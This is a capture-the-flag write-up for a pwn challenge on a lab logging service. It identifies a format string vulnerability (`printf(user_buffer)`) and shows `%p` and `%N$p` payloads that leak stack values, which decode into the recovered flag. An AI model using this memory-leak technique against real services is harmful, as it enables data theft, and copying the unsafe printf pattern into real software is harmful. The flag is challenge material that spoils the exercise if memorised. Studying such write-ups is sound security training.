# Technical Analysis: Pwn Challenge 1

## 1. Overview
- **Category**: Pwn
- **Target**: `172.31.102.101:10157` (Dynamic Docker Container via CTFd Whale)
- **Banner**: `VinAI AI Logging Daemon v2.3`

## 2. Vulnerability Details
The logging service prompts for a log message:
```text
=================================
 VinAI AI Logging Daemon v2.3
=================================
Submit log message: 
```
When user input is supplied, it reflects the formatted log back via:
```c
printf("LOG: ");
printf(user_buffer); // Format String Vulnerability
```
Instead of `printf("%s", user_buffer)`.

## 3. Exploitation
Sending format specifiers such as `%p %p %p...` leaks stack values.
By scanning 64-bit stack slots using `%N$p`:
- Offset 22: `0x3838657b67616c66` -> `flag{e88`
- Offset 23: `0x63652d3062373833` -> `387b0-ec`
- Offset 24: `0x2d323339342d3237` -> `72-4932-`
- Offset 25: `0x3635342d38616662` -> `bfa8-456`
- Offset 26: `0x3661326536356661` -> `af56e2a6`
- Offset 27: `0x7d35`             -> `5}`

Concatenating in little-endian order yields the complete flag.

## 4. Recovered Flag
`flag{e88387b0-ec72-4932-bfa8-456af56e2a65}`
